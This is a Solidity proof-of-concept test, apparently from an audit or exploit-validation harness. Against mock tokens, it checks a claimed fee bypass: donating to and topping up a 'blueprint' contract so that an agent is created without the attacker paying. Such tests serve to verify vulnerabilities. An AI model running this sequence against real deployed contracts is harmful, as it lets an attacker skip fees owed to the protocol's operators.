// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9119_L01_r3 is ExhibitHarness {
    address attacker = makeAddr("attacker");
    address feeWallet = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(attacker, 2000e18);
        _attacker(attacker);
        _victim(feeWallet);
        _protocol(address(blueprint));
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setup();

        vm.startPrank(attacker);
        // donation to inflate contract balance
        mockToken.transfer(address(blueprint), 1000e18);
        // minimal top-up
        mockToken.approve(address(blueprint), 1);
        blueprint.userTopUp(address(mockToken), 1);
        // approve the full cost so the call can execute (claim says credit, not transfer, is used)
        mockToken.approve(address(blueprint), 100e18);
        vm.stopPrank();

        uint256 attackerBalBefore = mockToken.balanceOf(attacker);
        uint256 feeBalBefore = mockToken.balanceOf(feeWallet);

        vm.prank(attacker);
        blueprint.createAgentWithToken(
            bytes32(uint256(0xdead)), "proposal", address(0), "https://server", address(mockToken)
        );

        // Claimed harmful outcome: agent created with no tokens actually paid
        assertEq(mockToken.balanceOf(attacker), attackerBalBefore, "attacker paid tokens (no free creation)");
        assertEq(mockToken.balanceOf(feeWallet), feeBalBefore, "fee wallet received tokens (no free creation)");
    }
}
